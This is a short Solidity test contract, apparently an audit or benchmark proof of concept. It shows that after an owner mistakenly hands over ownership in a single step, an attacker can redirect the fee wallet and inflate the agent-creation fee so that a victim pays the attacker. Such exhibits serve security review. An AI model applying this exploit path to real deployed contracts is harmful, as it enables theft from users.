// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L05_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim(victim);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(attacker);
        assertEq(blueprint.owner(), attacker, "ownership not transferred");

        // Attacker, now owner, redirects fee wallet and inflates the create-agent cost
        vm.startPrank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);
        vm.stopPrank();

        // Victim creates an agent, paying the inflated fee to the attacker
        bytes32 pid = keccak256("exploit_pid");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not receive inflated fee");
        assertEq(mockToken.balanceOf(victim), 4000e18, "victim did not lose inflated fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 5000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
